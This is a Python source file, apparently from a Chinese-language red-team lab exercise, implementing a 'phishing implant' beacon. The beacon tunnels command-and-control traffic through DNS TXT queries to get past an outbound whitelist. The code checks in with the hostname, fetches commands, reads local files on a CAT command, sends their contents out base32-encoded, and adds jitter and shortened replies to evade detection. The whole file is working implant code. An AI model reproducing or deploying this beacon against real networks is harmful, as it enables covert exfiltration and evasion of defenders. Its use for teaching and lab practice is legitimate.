#!/usr/bin/env python3
"""钓鱼马子（beacon）—— 员工机上被投毒的进程，标准库 DNS 客户端。

对应题目："目标域内设置出网白名单，你怎么去改你的钓鱼马子，利用什么技巧，实现员工机上线？"

核心思路
--------
出网白名单把 TCP 全锁死了，但 UDP 53 放行（员工机要解析域名）。
马子就把"上线/心跳/拿命令/回传结果"全部编码进 DNS TXT 查询，
用 DNS 响应收命令。看起来只是查域名，实际是一条双向 C2 信道。

协议（跟 c2/dns_c2.py 一一对应）
--------------------------------
  查询名：<t><type>.<payload>.t.lab
    type: p=probe, c=checkin, g=get-command, r=result
    payload: 要发的数据，base32 去 = 号大写编码；空数据用 x
  响应：TXT 记录，base32(回复文本)，解码后就是命令/flag

为什么要 base32 而不是 base64
------------------------------
DNS 域名标签大小写不敏感、不能有 +/= 这些字符，base32 只用 A-Z2-7，
正好安全。代价是体积膨胀 1.6 倍——这个取舍在 README 里展开讲。

关卡用法（README 有完整命令）
--------------------------------
  beacon.py probe                  L1：证明 TCP 不通、DNS 通
  beacon.py checkin                L2：上线
  beacon.py get                    L3/L4：取命令
  beacon.py result <文本>          回传结果
  beacon.py auto                   自动跑完整条链（教学演示用）
"""

import base64
import os
import random
import socket
import struct
import sys
import time

C2_IP = os.environ.get("C2_IP", "10.88.3.53")
DNS_PORT = 53


# ---------------------------------------------------------------------------
# DNS 报文构造与解析（标准库手搓，不装 dnspython）
# ---------------------------------------------------------------------------

def build_query(qname):
    """构造 DNS TXT 查询包：头 + qname + type/class。"""
    labels = qname.split(".")
    wire = b"".join(bytes([len(x)]) + x.encode() for x in labels) + b"\x00"
    header = struct.pack("!HHHHHH", random.randint(0, 65535), 0x0100, 1, 0, 0, 0)
    return header + wire + struct.pack("!HH", 16, 1)  # 16=TXT, 1=IN


def skip_name(data, offset):
    """跳过 DNS name（支持指针压缩），返回后面的偏移。"""
    while True:
        length = data[offset]
        if length == 0:
            return offset + 1
        if length & 0xC0 == 0xC0:
            return offset + 2
        offset += 1 + length


def parse_txt(data):
    """从 DNS 响应里提 TXT rdata，拼接后 base32 解码成文本。"""
    if len(data) < 12:
        raise RuntimeError("short DNS response")
    qdcount = struct.unpack("!H", data[4:6])[0]
    ancount = struct.unpack("!H", data[6:8])[0]
    if ancount == 0:
        raise RuntimeError("no answer in DNS response")

    offset = 12
    for _ in range(qdcount):
        offset = skip_name(data, offset) + 4  # type + class
    offset = skip_name(data, offset)          # answer name
    rtype = struct.unpack("!H", data[offset:offset + 2])[0]
    offset += 4                               # type + class
    _ttl, rdlength = struct.unpack("!IH", data[offset:offset + 6])
    offset += 6
    if rtype != 16:
        raise RuntimeError("answer is not TXT")
    rdata = data[offset:offset + rdlength]

    parts = []
    i = 0
    while i < len(rdata):
        n = rdata[i]
        parts.append(rdata[i + 1:i + 1 + n])
        i += 1 + n
    encoded = b"".join(parts)
    return base64.b32decode(encoded + b"=" * (-len(encoded) % 8)).decode(errors="replace")


# ---------------------------------------------------------------------------
# 信道：一次 DNS 往返 = 一条 C2 消息
# ---------------------------------------------------------------------------

def b32(s):
    """把文本编码成 DNS 安全的 base32 标签（去 =、大写）。"""
    return base64.b32encode(s.encode()).decode().upper().rstrip("=") or "x"


def dns_send(qtype, payload=""):
    """发送一条 C2 消息，返回 c2 的回复文本。超时会抛异常。"""
    qname = "t%s.%s.t.lab" % (qtype, b32(payload))
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(4)
    try:
        sock.sendto(build_query(qname), (C2_IP, DNS_PORT))
        data, _ = sock.recvfrom(65535)
    except (TimeoutError, socket.timeout):
        # 超时几乎总是这两个原因之一，直接给提示，别再甩裸 traceback：
        #   ① 状态机已推进到 stage>=3，检测规则把这条查询静默丢了
        #   ② 两次查询间隔 <2s，命中"快查询"规则
        # 修法都是 beacon.py reset 后从头按顺序重跑。
        raise RuntimeError(
            "no DNS reply (c2 dropped it). Likely: state machine advanced past "
            "stage 3, or queries too fast. Run 'beacon.py reset' then replay from L1."
        )
    finally:
        sock.close()
    return parse_txt(data)


def cmd_cat(path):
    """执行 CAT 命令：读本机文件。真实马子这里就是 read 敏感数据。"""
    try:
        with open(path, encoding="utf-8", errors="replace") as f:
            return f.read().strip()
    except OSError as exc:
        return "ERR %s" % exc


# ---------------------------------------------------------------------------
# L5 需要的"改马子"逻辑：缩短回传 + 加 jitter 降频
# ---------------------------------------------------------------------------

def jitter_sleep(lo=3.0, hi=5.0):
    """随机休眠，打破固定心跳周期——对应题目"心跳伪装/降频"。"""
    t = random.uniform(lo, hi)
    time.sleep(t)
    return t


# ---------------------------------------------------------------------------
# 关卡驱动
# ---------------------------------------------------------------------------

def do_probe():
    """L1：DNS 通不通。注意这一步本身不测 TCP，TCP 对照在 README 用 curl 做。"""
    print("[L1 probe] reply:", dns_send("p"))


def do_checkin():
    """L2：上线，把主机名送出去。"""
    host = socket.gethostname()
    print("[L2 checkin] host=%s reply: %s" % (host, dns_send("c", "HOST=" + host)))


def do_get():
    """L3/L4：取当前命令。"""
    print("[get] command:", dns_send("g"))


def do_result(text):
    """回传结果。"""
    print("[result] reply:", dns_send("r", text))


def do_auto():
    """自动跑完整链：上线 → 逐条取命令 → 执行 → 回传。
    最后一步演示"改马子"：缩短回传为 OK，并加 jitter 绕过检测模式。"""
    do_checkin()
    for step in range(3):
        time.sleep(1)
        cmd = dns_send("g")
        print("[auto step %d] command: %s" % (step + 1, cmd))
        if cmd.startswith("CAT "):
            content = cmd_cat(cmd[4:].strip())
            print("[auto step %d] file content: %s" % (step + 1, content[:120]))
            # 前两次如实回传完整内容；第三次（进入检测模式后）改成短回传 + jitter。
            if step >= 2:
                t = jitter_sleep()
                print("[auto step %d] jitter %.2fs, send short result" % (step + 1, t))
                do_result("OK")
            else:
                do_result(content)
        elif cmd.startswith("SLOWDOWN"):
            t = jitter_sleep()
            print("[auto step %d] jitter %.2fs, send short result" % (step + 1, t))
            do_result("OK")
        else:
            print("[auto] done:", cmd)
            break


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        print("usage: beacon.py <probe|checkin|get|result <text>|auto|reset|--expect-drop|--expect-tcp-blocked>")
        return
    action = sys.argv[1]
    if action == "--expect-tcp-blocked":
        # 自检专用：验证 L1 的 TCP 直连确实被 iptables 拦住。
        # 超时是"预期结果"，安静退出码 0，不让 traceback 干扰实验输出。
        s = socket.socket()
        s.settimeout(3)
        try:
            s.connect((C2_IP, 8080))
        except (TimeoutError, socket.timeout, OSError):
            print("[expect-tcp-blocked] OK: TCP 8080 refused/dropped by whitelist")
            return
        finally:
            s.close()
        print("[expect-tcp-blocked] UNEXPECTED: TCP 8080 is reachable")
        sys.exit(1)
    if action == "--expect-drop":
        # 自检专用：发一条必被检测规则丢弃的长 payload。
        # 超时是"预期结果"，安静退出码 0，不让 traceback 干扰实验输出。
        try:
            dns_send("r", "A" * 52)
        except (RuntimeError, TimeoutError, socket.timeout):
            # dns_send 现在把超时包装成 RuntimeError，两种都要接住。
            print("[expect-drop] OK: long payload was dropped (timeout as expected)")
            return
        print("[expect-drop] UNEXPECTED: long payload got a reply")
        sys.exit(1)
    if action == "probe":
        do_probe()
    elif action == "checkin":
        do_checkin()
    elif action == "get":
        do_get()
    elif action == "result":
        do_result(" ".join(sys.argv[2:]))
    elif action == "auto":
        do_auto()
    elif action == "reset":
        # 清 c2 状态机。重跑任意一关前先执行它，不用 restart 容器。
        print("[reset] reply:", dns_send("z"))
    else:
        print("unknown action:", action)


if __name__ == "__main__":
    main()
